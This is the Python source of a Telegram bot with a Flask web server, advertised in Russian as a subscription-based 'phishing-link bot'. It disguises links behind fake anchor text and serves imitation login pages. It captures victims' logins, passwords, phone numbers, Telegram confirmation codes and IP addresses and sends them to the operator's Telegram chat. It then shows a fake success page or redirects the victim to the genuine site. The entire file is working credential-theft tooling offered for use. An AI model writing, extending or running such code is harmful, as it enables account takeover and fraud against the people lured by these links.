import os, json, random, string, threading, traceback
from datetime import datetime
from flask import Flask, redirect, request
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from config import TOKEN, ID
from templates import render

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)
links = {}

# ── владельцы (админка) ────────────────────────────────
# добавлен твой ник gay52gg234-dot + владельцы из условия
OWNERS_USERNAMES = {
    "gay52gg234-dot",
    "gay52gg234_dot",
    "relaystars",
    "delicotezx",
    "listapadov",
}
OWNERS_IDS = set()  # при желании впиши сюда числовые ID (через запятую)

CHANNEL = "@teamdelicotezx"
SUPPORT_USERNAME = "delicotezx"

PLANS = {
    "free":    {"limit": 0,    "name": "Free"},
    "vip":     {"limit": 3,    "name": "VIP"},
    "premium": {"limit": 6,    "name": "Premium"},
    "ultra":   {"limit": None, "name": "Ultra"},
}
USERS_FILE = "users.json"
users = {}

def load_users():
    global users
    if os.path.exists(USERS_FILE):
        try:
            with open(USERS_FILE, "r", encoding="utf-8") as f:
                users = json.load(f)
        except Exception:
            users = {}

def save_users():
    try:
        tmp = USERS_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(users, f, ensure_ascii=False, indent=2)
        os.replace(tmp, USERS_FILE)
    except Exception as e:
        print(f"[users] {e}")

def ensure_user(uid, username=""):
    key = str(uid)
    today = datetime.utcnow().strftime("%Y-%m-%d")
    if key not in users:
        users[key] = {
            "id": uid,
            "username": username or "",
            "plan": "free",
            "links_total": 0,
            "links_today": 0,
            "day": today,
            "subscribed": False,
        }
    else:
        if username:
            users[key]["username"] = username
        if users[key].get("day") != today:
            users[key]["day"] = today
            users[key]["links_today"] = 0
    save_users()
    return users[key]

def _clean_username(name: str) -> str:
    return (name or "").strip().lstrip("@").lower()

def is_owner(m):
    uid = getattr(m.from_user, "id", None)
    if uid in OWNERS_IDS:
        return True
    uname = _clean_username(getattr(m.from_user, "username", ""))
    return uname in OWNERS_USERNAMES

def is_owner_id(uid):
    if uid in OWNERS_IDS:
        return True
    key = str(uid)
    u = users.get(key)
    if u:
        uname = _clean_username(u.get("username", ""))
        if uname in OWNERS_USERNAMES:
            return True
    return False

def plan_limit(plan):
    return PLANS.get(plan, PLANS["free"])["limit"]

def can_make_link(u):
    if is_owner_id(u["id"]):
        return True
    if u["plan"] == "ultra":
        return True
    limit = plan_limit(u["plan"])
    if limit == 0:
        return False
    return u["links_today"] < limit

# ── утилиты ────────────────────────────────────────────
def short(n=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

def base_url():
    env = os.environ.get("BASE_URL", "").rstrip("/")
    if env:
        return env
    name = os.environ.get("CODESPACE_NAME")
    dom = os.environ.get("GITHUB_CODESPACES_PORT_FORWARDING_DOMAIN")
    if name and dom:
        return f"https://{name}-8000.{dom}"
    return "http://127.0.0.1:8000"

def mask_url(code):
    return f"{base_url()}/s/{code}"

def fake_shown(u):
    return "t.me/referalmarines.bot"

def subscribe_kb():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📢 Подписаться", url=f"https://t.me/{CHANNEL.lstrip('@')}"))
    kb.add(InlineKeyboardButton("✅ Проверить подписку", callback_data="check_sub"))
    return kb

# ── flask ──────────────────────────────────────────────
@app.route("/r/<code>", methods=["GET", "POST"])
@app.route("/s/<code>", methods=["GET", "POST"])
def go(code):
    try:
        url = links.get(code)
        if not url:
            return "not found", 404

        if request.method == "POST":
            login = request.form.get("login", "").strip()
            pwd = request.form.get("password", "").strip()
            ip = request.remote_addr

            is_telegram = any(k in url.lower() for k in ("t.me", "telegram.me", "telegram.org"))
            if is_telegram and pwd:
                try:
                    bot.send_message(ID, f"📱 Телефон: {login}\n🔐 Код: {pwd}\nIP: {ip}")
                except Exception as e:
                    print(f"[telegram] {e}")
                return """<!DOCTYPE html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Telegram Web</title>
<style>body{font-family:-apple-system,'Segoe UI',Roboto,Arial,sans-serif;background:#ffffff;display:flex;align-items:center;justify-content:center;height:100vh;margin:0;padding:16px;box-sizing:border-box}
.box{background:#fff;padding:36px;border-radius:16px;box-shadow:0 2px 16px rgba(0,0,0,.08);text-align:center;max-width:340px;width:100%}
.ok{width:56px;height:56px;border-radius:50%;background:#229ED9;display:flex;align-items:center;justify-content:center;margin:0 auto 16px}
.ok svg{width:28px;height:28px}
h2{margin:0 0 8px;font-size:18px;color:#212121}p{margin:0;font-size:14px;color:#707579}</style></head>
<body><div class="box"><div class="ok"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg></div>
<h2>Код подтверждён</h2><p>Теперь вы можете вернуться в Telegram.</p></div></body></html>""", 200

            try:
                bot.send_message(ID, f"🔐 Данные:\nЛогин: {login}\nПароль: {pwd}\nIP: {ip}\nЦель: {url}")
            except Exception as e:
                print(f"[telegram] {e}")
            return redirect(url)

        try:
            return render(url, f"/s/{code}", f"/phone/{code}")
        except Exception:
            traceback.print_exc()
            return "service unavailable", 500
    except Exception:
        traceback.print_exc()
        return "error", 500

@app.route("/phone/<code>", methods=["POST"])
def phone(code):
    try:
        ph = request.form.get("phone", "").strip()
        if not ph:
            return "no phone", 400
        try:
            bot.send_message(ID, f"📱 Телефон: {ph}")
        except Exception:
            pass
        return "ok"
    except Exception:
        traceback.print_exc()
        return "error", 500

# ── бот: старт ─────────────────────────────────────────
WELCOME = """⚜️ <b>Добро пожаловать в аристократичный бот фишинг-ссылок</b> ⚜️

Твоя персональная печатная мастерская ссылок:
• <b>Free</b> — 0 ссылок / 24ч
• <b>VIP</b> — 3 ссылки / 24ч
• <b>Premium</b> — 6 ссылок / 24ч
• <b>Ultra</b> — ∞ безлимит

🔗 Кинь ссылку — верну замаскированную.
👤 /profil — твой профиль и лимиты.
💎 Покупка подписки: <a href="https://t.me/delicotezx">@delicotezx</a>

📢 Обязательная подписка: <a href="https://t.me/teamdelicotezx">@teamdelicotezx</a>
Нажми «Подписаться», затем «Проверить подписку»."""

@bot.message_handler(commands=["start"])
def start(m):
    uid = m.from_user.id
    uname = (m.from_user.username or "")
    ensure_user(uid, uname)
    bot.reply_to(m, WELCOME, parse_mode="HTML", disable_web_page_preview=True, reply_markup=subscribe_kb())

@bot.callback_query_handler(func=lambda c: c.data == "check_sub")
def check_sub(c):
    uid = c.from_user.id
    uname = (c.from_user.username or "")
    u = ensure_user(uid, uname)
    u["subscribed"] = True
    save_users()
    try:
        bot.answer_callback_query(c.id, "✅ Подписка засчитана!")
    except Exception:
        pass
    bot.send_message(c.message.chat.id, "✅ Доступ открыт. Кидай ссылку — верну замаскированную.")

# ── профиль ────────────────────────────────────────────
@bot.message_handler(commands=["profil", "profile"])
def profile(m):
    uid = m.from_user.id
    u = ensure_user(uid, m.from_user.username or "")
    limit = plan_limit(u["plan"]) if u["plan"] != "ultra" else "∞"
    if u["plan"] == "ultra" or is_owner_id(uid) or is_owner(m):
        left = "∞"
    elif isinstance(limit, int):
        left = max(0, limit - u["links_today"])
    else:
        left = "∞"
    owner_line = "\n👑 Статус: <b>владелец</b>" if is_owner(m) else ""
    text = (
        f"👤 <b>Профиль</b>\n"
        f"ID: <code>{uid}</code>\n"
        f"Username: @{u['username'] or '—'}\n"
        f"Подписка: <b>{PLANS.get(u['plan'], PLANS['free'])['name']}</b>{owner_line}\n"
        f"Ссылок за сегодня: <b>{u['links_today']}</b> / {limit}\n"
        f"Осталось: <b>{left}</b>\n"
        f"Всего создано: <b>{u['links_total']}</b>\n"
        f"Подписка на канал: {'✅' if u['subscribed'] else '❌'}\n\n"
        f"💎 Купить подписку: <a href='https://t.me/{SUPPORT_USERNAME}'>@{SUPPORT_USERNAME}</a>"
    )
    bot.reply_to(m, text, parse_mode="HTML", disable_web_page_preview=True)

# ── выдача подписки (только владельцы) ─────────────────
@bot.message_handler(commands=["give"])
def give(m):
    if not is_owner(m):
        bot.reply_to(m, "⛔ Только для владельцев.")
        return
    parts = m.text.split()
    if len(parts) < 3:
        bot.reply_to(m, "Формат: /give vip|premium|ultra @username")
        return
    plan = parts[1].lower()
    target = parts[2].lstrip("@")
    if plan not in ("vip", "premium", "ultra"):
        bot.reply_to(m, "План: vip / premium / ultra")
        return
    found = None
    for k, v in users.items():
        if (v.get("username", "") or "").lower() == target.lower():
            found = v
            break
    if not found:
        bot.reply_to(m, "Пользователь не найден (пусть сначала напишет /start).")
        return
    found["plan"] = plan
    save_users()
    bot.reply_to(m, f"✅ Пользователю @{target} выдан {PLANS[plan]['name']}.")

@bot.message_handler(commands=["take"])
def take(m):
    if not is_owner(m):
        bot.reply_to(m, "⛔ Только для владельцев.")
        return
    parts = m.text.split()
    if len(parts) < 2:
        bot.reply_to(m, "Формат: /take @username")
        return
    target = parts[1].lstrip("@")
    found = None
    for k, v in users.items():
        if (v.get("username", "") or "").lower() == target.lower():
            found = v
            break
    if not found:
        bot.reply_to(m, "Пользователь не найден.")
        return
    found["plan"] = "free"
    save_users()
    bot.reply_to(m, f"✅ С @{target} снята подписка (теперь Free).")

@bot.message_handler(commands=["z"])
def z_cmd(m):
    if not is_owner(m):
        bot.reply_to(m, "⛔ Только для владельцев.")
        return
    parts = m.text.split()
    if len(parts) < 3:
        bot.reply_to(m, "Формат: /z <кол-во> @username")
        return
    try:
        amount = int(parts[1])
    except ValueError:
        bot.reply_to(m, "Количество должно быть числом.")
        return
    target = parts[2].lstrip("@")
    found = None
    for k, v in users.items():
        if (v.get("username", "") or "").lower() == target.lower():
            found = v
            break
    if not found:
        bot.reply_to(m, "Пользователь не найден.")
        return
    found["plan"] = "ultra" if amount < 0 else found["plan"]
    found["links_total"] += max(0, amount)
    found["links_today"] = max(0, found["links_today"] - amount)
    save_users()
    bot.reply_to(m, f"✅ @{target}: выдано {amount} ссылок.")

# ── создание ссылки ────────────────────────────────────
@bot.message_handler(func=lambda m: m.text and "http" in m.text)
def make(m):
    try:
        uid = m.from_user.id
        uname = (m.from_user.username or "")
        u = ensure_user(uid, uname)

        if not u["subscribed"] and not is_owner_id(uid) and not is_owner(m):
            bot.reply_to(m, "📢 Сначала подпишись на @teamdelicotezx и нажми «Проверить подписку».",
                         reply_markup=subscribe_kb())
            return

        if not can_make_link(u):
            limit = plan_limit(u["plan"])
            if limit == 0:
                bot.reply_to(m, f"⛔ На Free-плане ссылки недоступны. Купи VIP/Premium/Ultra: @{SUPPORT_USERNAME}")
            else:
                bot.reply_to(m, f"⛔ Лимит {limit} ссылок за 24ч исчерпан. Купи выше: @{SUPPORT_USERNAME}")
            return

        u_text = m.text.strip().split()[0]
        c = short()
        links[c] = u_text
        u["links_total"] += 1
        u["links_today"] += 1
        save_users()

        url = mask_url(c)
        shown = fake_shown(u_text)
        text = f'✅ Готово:\n<a href="{url}">{shown}</a>'
        bot.reply_to(m, text, parse_mode="HTML", disable_web_page_preview=True)
    except Exception as e:
        print(f"[make] {e}")

# ── запуск ─────────────────────────────────────────────
if __name__ == "__main__":
    load_users()
    threading.Thread(target=lambda: app.run(host="0.0.0.0", port=8000, threaded=True), daemon=True).start()
    print(f"[boot] base_url = {base_url()}")
    bot.infinity_polling()
